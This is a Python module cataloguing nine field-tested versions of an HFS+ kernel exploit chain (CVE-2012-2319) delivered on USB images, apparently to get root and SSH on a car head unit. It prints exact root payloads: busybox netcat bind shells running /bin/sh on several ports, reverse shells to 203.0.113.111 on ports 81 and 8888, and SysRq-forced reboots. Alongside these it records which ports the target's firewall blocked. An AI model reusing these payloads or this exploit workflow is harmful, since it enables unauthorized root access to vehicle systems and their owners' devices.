"""Documented v1-v9 exploit-version catalog for Tony's 130.008.003 HFS+ chain.

This module contains metadata transcribed from Tony's 2026-12-29 answers.
It is not an exploit builder: the original Python builders were listed with
hashes in his manifest but have not been transferred to this repo.
"""

from __future__ import annotations

from dataclasses import dataclass, replace

WORKQUEUE_ROOT = "P/experiments/umh_bypass_sshd_2026-12-27"
TOOLS_DIR = f"{WORKQUEUE_ROOT}/tools"
POC_DIR = f"{WORKQUEUE_ROOT}/poc"
FALLBACK_DIR = "P/experiments/fallback_shell_2026-12-25"
KERNEL_AUDIT_DIR = "P/experiments/kernel_fs_audit_2026-12-24"

BASE_INPUT = f"{KERNEL_AUDIT_DIR}/poc/hfsplus_base.img"
BASE_RAW = (
    f"{FALLBACK_DIR}/poc/hfsplus_cve2012_2319_rop_nc_shell_compact.img"
)
BASE_USB = (
    f"{FALLBACK_DIR}/poc/"
    "usb_hfsplus_cve2012_2319_rop_nc_shell_compact.img"
)
KERNEL_ELF = f"{KERNEL_AUDIT_DIR}/evidence/vmlinux.elf"
KERNEL_CONFIG = f"{KERNEL_AUDIT_DIR}/evidence/main_kernel.config"
MODULE_REFERENCE = f"{KERNEL_AUDIT_DIR}/modules/file_00486.bin"
MODULE_INSTALLED_08 = (
    "F/analysis/firmware/psdzdata_4_02_13/extracted/"
    "appfs_130_008_003_flat/regular_files/file_00486.bin"
)
ROP_REPORT = (
    f"{KERNEL_AUDIT_DIR}/"
    "INFORME_ROP_HFS_CVE2012_2319_ROOT_SSHD_2026-12-24.md"
)
KERNEL_AUDIT_REPORT = (
    f"{KERNEL_AUDIT_DIR}/INFORME_AUDITORIA_FS_KERNEL_2026-12-24.md"
)
MASTER_REPORT = (
    f"{WORKQUEUE_ROOT}/"
    "INFORME_MAESTRO_ENTRYNAV_ROOT_SSH_CARPLAY_2026-12-27.md"
)
PRE_ROP_REPORT = (
    f"{KERNEL_AUDIT_DIR}/"
    "INFORME_VALIDACION_PREROP_COMPACTA_V5_2026-12-25.md"
)

# Validator and field-tool paths from Appendix A.7.
FIELD_TOOLS = (
    f"{TOOLS_DIR}/reverse_shell_server.py",
    f"{TOOLS_DIR}/v8_3806_monitor.py",
    f"{TOOLS_DIR}/tcp_probe.py",
    f"{TOOLS_DIR}/did_query.py",
)

# The manifest contains these four v11 validator/evidence files, but no
# v10/v11 builder or image and no mention of v11 in the answer text.
UNEXPLAINED_V11 = (
    f"{TOOLS_DIR}/unicorn_workqueue_v11_fullpath.py",
    f"{TOOLS_DIR}/unicorn_workqueue_v11_helper_unit.py",
    f"{WORKQUEUE_ROOT}/evidence/unicorn_workqueue_v11_fullpath.txt",
    f"{WORKQUEUE_ROOT}/evidence/unicorn_workqueue_v11_helper_unit.txt",
)


@dataclass(frozen=True)
class VersionSpec:
    """One field-tested or offline-tested workqueue image version."""

    version: str
    codename: str
    builder: str
    raw_image: str
    usb_image: str
    payload: str | None
    payload_fragments: tuple[str, ...]
    payload_note: str
    listener_ports: tuple[int, ...]
    reverse_ports: tuple[int, ...]
    validators: tuple[str, ...]
    field_outcome: str
    root_helper: str
    shell_obtained: bool
    field_tested: bool
    has_reboot_marker: bool
    notes: str = ""


def _tools(*names: str) -> tuple[str, ...]:
    return tuple(f"{TOOLS_DIR}/{name}" for name in names)


VERSIONS: tuple[VersionSpec, ...] = (
    VersionSpec(
        version="v1",
        codename="probe",
        builder=f"{TOOLS_DIR}/build_workqueue_probe.py",
        raw_image=(
            f"{POC_DIR}/"
            "hfsplus_cve2012_2319_probe_workqueue_nc3806_sysrq20_"
            "nofallback_2026-12-27.raw.img"
        ),
        usb_image=(
            f"{POC_DIR}/"
            "usb_hfsplus_cve2012_2319_probe_workqueue_nc3806_sysrq20_"
            "nofallback_2026-12-27.usb.img"
        ),
        payload=None,
        payload_fragments=("(sleep 20;echo b>/proc/sysrq-trigger)&",),
        payload_note=(
            "Full payload was not printed in the transferred answer texts. "
            "Documented as a 3806 listener in exec plus a background "
            "20-second SysRq marker."
        ),
        listener_ports=(3806,),
        reverse_ports=(),
        validators=_tools(
            "unicorn_workqueue_fullpath.py",
            "unicorn_workqueue_call_unit.py",
            "unicorn_workqueue_helper_unit.py",
        ),
        field_outcome=(
            "Restart at 16:43:09 was attributed to v1 at the time, but the "
            "background marker requires /dev/null and cannot be trusted; "
            "the foreground 3806 listener was never observed. Not a genuine "
            "root proof."
        ),
        root_helper="not_genuine",
        shell_obtained=False,
        field_tested=True,
        has_reboot_marker=True,
        notes=(
            "Earlier report treated this as a root proof; Tony's follow-up "
            "corrected this. Do not count v1 as helper proof."
        ),
    ),
    VersionSpec(
        version="v2",
        codename="robust",
        builder=f"{TOOLS_DIR}/build_workqueue_robust_probe.py",
        raw_image=(
            f"{POC_DIR}/"
            "hfsplus_cve2012_2319_probe_workqueue_nc3806_3807_robust_"
            "nofallback_2026-12-27.raw.img"
        ),
        usb_image=(
            f"{POC_DIR}/"
            "usb_hfsplus_cve2012_2319_probe_workqueue_nc3806_3807_robust_"
            "nofallback_2026-12-27.usb.img"
        ),
        payload=None,
        payload_fragments=(),
        payload_note=(
            "Full payload was not printed in the transferred answer texts. "
            "Documented as background listeners on 3806/3807 plus iptables, "
            "with no marker."
        ),
        listener_ports=(3806, 3807),
        reverse_ports=(),
        validators=_tools(
            "unicorn_workqueue_robust_fullpath.py",
            "unicorn_workqueue_robust_helper_unit.py",
            "test_robust_script_chroot.sh",
        ),
        field_outcome=(
            "HU stayed on 'leyendo'; no listener and no marker. No root proof."
        ),
        root_helper="not_proven",
        shell_obtained=False,
        field_tested=True,
        has_reboot_marker=False,
        notes="Background jobs and iptables inside the helper are a known bad design.",
    ),
    VersionSpec(
        version="v3",
        codename="sentinel",
        builder=f"{TOOLS_DIR}/build_workqueue_sentinel_probe.py",
        raw_image=(
            f"{POC_DIR}/"
            "hfsplus_cve2012_2319_probe_workqueue_nc65200_3490_sentinel_"
            "nofallback_2026-12-27.raw.img"
        ),
        usb_image=(
            f"{POC_DIR}/"
            "usb_hfsplus_cve2012_2319_probe_workqueue_nc65200_3490_sentinel_"
            "nofallback_2026-12-27.usb.img"
        ),
        payload=(
            "/bin/busybox nc -ll -p65200 -e/bin/sh&"
            "/bin/busybox nc -ll -p3490 -e/bin/sh&"
            "(/bin/sleep 90;[ -e /tmp/.wq2 ]||echo b>/proc/sysrq-trigger);"
            "/bin/sleep 86400"
        ),
        payload_fragments=(),
        payload_note="Exact script from HF-03; passed to /bin/sh -c by the helper.",
        listener_ports=(65200, 3490),
        reverse_ports=(),
        validators=_tools(
            "unicorn_workqueue_sentinel_fullpath.py",
            "unicorn_workqueue_sentinel_helper_unit.py",
            "test_sentinel_script_chroot.sh",
            "test_nodevnull_chroot.sh",
        ),
        field_outcome=(
            "Root helper proven by the foreground SysRq marker at 17:24:30.803. "
            "No listener/shell; background nc failed because the helper context "
            "lacks /dev/null, and 65200/3490 were not reachable through the "
            "field firewall."
        ),
        root_helper="proven",
        shell_obtained=False,
        field_tested=True,
        has_reboot_marker=True,
        notes="Hardware proof of the workqueue root-helper endpoint, not of a shell.",
    ),
    VersionSpec(
        version="v4",
        codename="foreground",
        builder=f"{TOOLS_DIR}/build_workqueue_foreground_probe.py",
        raw_image=(
            f"{POC_DIR}/"
            "hfsplus_cve2012_2319_probe_workqueue_nc65200_3490_foreground_"
            "2026-12-27.raw.img"
        ),
        usb_image=(
            f"{POC_DIR}/"
            "usb_hfsplus_cve2012_2319_probe_workqueue_nc65200_3490_"
            "foreground_2026-12-27.usb.img"
        ),
        payload=(
            "/bin/busybox nc -ll -p65200 -e/bin/sh||"
            "/bin/busybox nc -ll -p3490 -e/bin/sh"
        ),
        payload_fragments=(),
        payload_note=(
            "Exact script from the 08 report; foreground only, no marker. "
            "Note that 3490 is only tried if the 65200 nc exits."
        ),
        listener_ports=(65200, 3490),
        reverse_ports=(),
        validators=_tools(
            "unicorn_workqueue_foreground_fullpath.py",
            "unicorn_workqueue_foreground_helper_unit.py",
            "test_foreground_final_chroot.sh",
            "test_v4_marker_nodevnull.sh",
        ),
        field_outcome=(
            "No connection on 65200/3490; about 5 minutes 'leyendo'; manual "
            "restart; no marker. No root proof."
        ),
        root_helper="not_proven",
        shell_obtained=False,
        field_tested=True,
        has_reboot_marker=False,
        notes="Field firewall blocked 65200/3490 on eth0.",
    ),
    VersionSpec(
        version="v5",
        codename="timeout",
        builder=f"{TOOLS_DIR}/build_workqueue_timeout_probe.py",
        raw_image=(
            f"{POC_DIR}/"
            "hfsplus_cve2012_2319_probe_workqueue_timeout_nc65200_sysrq60_"
            "2026-12-27.raw.img"
        ),
        usb_image=(
            f"{POC_DIR}/"
            "usb_hfsplus_cve2012_2319_probe_workqueue_timeout_nc65200_"
            "sysrq60_2026-12-27.usb.img"
        ),
        payload=(
            "/usr/bin/timeout -t 60 /usr/bin/nc -ll -p65200 -e/bin/sh;"
            "[ -e /tmp/.wqo ]&&exec /usr/bin/nc -ll -p65200 -e/bin/sh"
            "||echo b>/proc/sysrq-trigger"
        ),
        payload_fragments=(),
        payload_note="Exact script from HF-03; foreground only.",
        listener_ports=(65200,),
        reverse_ports=(),
        validators=_tools(
            "unicorn_workqueue_timeout_fullpath.py",
            "unicorn_workqueue_timeout_helper_unit.py",
            "test_timeout_probe_nodevnull.sh",
        ),
        field_outcome=(
            "Root helper proven by the foreground SysRq marker at 18:04:17. "
            "No listener/shell; port 65200 was blocked. The stick was left in "
            "and caused a reboot loop."
        ),
        root_helper="proven",
        shell_obtained=False,
        field_tested=True,
        has_reboot_marker=True,
        notes="Second hardware root-helper proof.",
    ),
    VersionSpec(
        version="v6",
        codename="reverse",
        builder=f"{TOOLS_DIR}/build_workqueue_reverse_probe.py",
        raw_image=(
            f"{POC_DIR}/"
            "hfsplus_cve2012_2319_probe_workqueue_reverse81_sysrq90_"
            "2026-12-27.raw.img"
        ),
        usb_image=(
            f"{POC_DIR}/"
            "usb_hfsplus_cve2012_2319_probe_workqueue_reverse81_sysrq90_"
            "2026-12-27.usb.img"
        ),
        payload=None,
        payload_fragments=(
            "/usr/bin/timeout -t 90 /usr/bin/nc 203.0.113.111 81 -e/bin/sh;"
            "[ -e /tmp/.wqo ]&&exec ",
            "||echo b>/proc/sysrq-trigger",
        ),
        payload_note=(
            "Answer text elided the exec target ('exec ...'). Exact full "
            "script is only in the un-transferred builder. The fragments are "
            "quoted as printed."
        ),
        listener_ports=(),
        reverse_ports=(81,),
        validators=_tools(
            "unicorn_workqueue_reverse_fullpath.py",
            "unicorn_workqueue_reverse_helper_unit.py",
            "test_reverse_nodevnull.sh",
        ),
        field_outcome=(
            "Zero reverse connections on 81; Windows Ethernet was in the "
            "Public profile until 18:26:43. Restart at 18:23:14 is consistent "
            "with the 90-s marker but was not directly logged."
        ),
        root_helper="inferred",
        shell_obtained=False,
        field_tested=True,
        has_reboot_marker=True,
        notes="Strong inference only, not primary proof.",
    ),
    VersionSpec(
        version="v7",
        codename="reverse_dual",
        builder=f"{TOOLS_DIR}/build_workqueue_reverse_dual_probe.py",
        raw_image=(
            f"{POC_DIR}/"
            "hfsplus_cve2012_2319_probe_workqueue_reverse_dual81_8888_"
            "2026-12-27.raw.img"
        ),
        usb_image=(
            f"{POC_DIR}/"
            "usb_hfsplus_cve2012_2319_probe_workqueue_reverse_dual81_8888_"
            "2026-12-27.usb.img"
        ),
        payload=(
            "PATH=/usr/bin;I=203.0.113.111;for p in 81 8888;do "
            "timeout -t 20 nc $I $p -e/bin/sh;[ -e /tmp/.wqo ]&&exec "
            "nc $I $p -e/bin/sh;done;echo b>/proc/sysrq-trigger"
        ),
        payload_fragments=(),
        payload_note="Exact loop from HF-04.",
        listener_ports=(),
        reverse_ports=(81, 8888),
        validators=_tools(
            "unicorn_workqueue_reverse_dual_fullpath.py",
            "unicorn_workqueue_reverse_dual_helper_unit.py",
            "test_reverse_dual_nodevnull.sh",
        ),
        field_outcome=(
            "No reverse connection and no restart for about 7 minutes; trigger "
            "not reached. The later white screen was an unrelated HBMost "
            "SIGABRT, not the marker."
        ),
        root_helper="not_proven",
        shell_obtained=False,
        field_tested=True,
        has_reboot_marker=True,
        notes="8888 was not permitted on eth0 in field mode.",
    ),
    VersionSpec(
        version="v8",
        codename="v8_reverse81_listen3806",
        builder=f"{TOOLS_DIR}/build_workqueue_v8_probe.py",
        raw_image=(
            f"{POC_DIR}/"
            "hfsplus_cve2012_2319_probe_workqueue_v8_reverse81_listen3806_"
            "2026-12-28.raw.img"
        ),
        usb_image=(
            f"{POC_DIR}/"
            "usb_hfsplus_cve2012_2319_probe_workqueue_v8_reverse81_"
            "listen3806_2026-12-28.usb.img"
        ),
        payload=(
            "/usr/bin/timeout -t 40 nc $I 81 -e/bin/sh;"
            "[ -e /tmp/.wqo ]&&exec nc $I 81 -e/bin/sh;"
            "timeout -t 300 nc -ll -p3806 -e/bin/sh"
        ),
        payload_fragments=(),
        payload_note=(
            "Exact command from HF-04; $I = 203.0.113.111 for the 08 run. "
            "Foreground only, no marker/reboot."
        ),
        listener_ports=(3806,),
        reverse_ports=(81,),
        validators=_tools(
            "unicorn_workqueue_v8_fullpath.py",
            "unicorn_workqueue_v8_helper_unit.py",
            "test_v8_nodevnull.sh",
        ),
        field_outcome=(
            "Negative: about 10 minutes 'leyendo', no connection on 81 or "
            "3806. No marker, so trigger-vs-helper failure is unresolved."
        ),
        root_helper="not_proven",
        shell_obtained=False,
        field_tested=True,
        has_reboot_marker=False,
        notes="Best non-rebooting probe design; still failed on 08.",
    ),
    VersionSpec(
        version="v9",
        codename="v9_busybox_reverse81_8888_sysrq",
        builder=f"{TOOLS_DIR}/build_workqueue_v9_probe.py",
        raw_image=(
            f"{POC_DIR}/"
            "hfsplus_cve2012_2319_probe_workqueue_v9_busybox_reverse81_"
            "8888_sysrq_2026-12-28.raw.img"
        ),
        usb_image=(
            f"{POC_DIR}/"
            "usb_hfsplus_cve2012_2319_probe_workqueue_v9_busybox_reverse81_"
            "8888_sysrq_2026-12-28.usb.img"
        ),
        payload=None,
        payload_fragments=(),
        payload_note=(
            "Exact script was not printed. Documented as /bin/busybox nc -w 15 "
            "to 81 then 8888, sentinel then persistent reverse, then SysRq marker."
        ),
        listener_ports=(),
        reverse_ports=(81, 8888),
        validators=_tools(
            "unicorn_workqueue_v9_fullpath.py",
            "unicorn_workqueue_v9_helper_unit.py",
            "test_v9_nodevnull.sh",
        ),
        field_outcome=(
            "Offline build, Unicorn and chroot validation PASS. The USB image "
            "was written at 18:17:38 CST on 2026-12-28, but insertion was not "
            "confirmed and there is no validated field result."
        ),
        root_helper="not_tested",
        shell_obtained=False,
        field_tested=False,
        has_reboot_marker=True,
        notes="No R2-pure/debug/authorized_keys/sshd attempt has ever been run.",
    ),
)

VERSION_MAP: dict[str, VersionSpec] = {spec.version: spec for spec in VERSIONS}


def get_version(version: str) -> VersionSpec:
    """Return one version or raise a helpful error."""
    try:
        return VERSION_MAP[version]
    except KeyError as exc:
        valid = ", ".join(spec.version for spec in VERSIONS)
        raise ValueError(f"unknown version {version!r}; choose from {valid}") from exc


def render_payload(spec: VersionSpec) -> str:
    """Return an exact script, a clearly marked fragment, or a gap notice."""
    if spec.payload is not None:
        return spec.payload
    lines = ["EXACT FULL PAYLOAD NOT AVAILABLE IN THE TRANSFERRED ANSWERS"]
    if spec.payload_fragments:
        lines.append("Documented fragments:")
        lines.extend(f"  {fragment!r}" for fragment in spec.payload_fragments)
    lines.append(f"Note: {spec.payload_note}")
    return "\n".join(lines)


def with_ports(spec: VersionSpec, forward: tuple[int, ...] | None = None,
               reverse: tuple[int, ...] | None = None) -> VersionSpec:
    """Return a copy with listener/reverse ports overridden for a test."""
    updates: dict[str, tuple[int, ...]] = {}
    if forward is not None:
        updates["listener_ports"] = forward
    if reverse is not None:
        updates["reverse_ports"] = reverse
    return replace(spec, **updates) if updates else spec
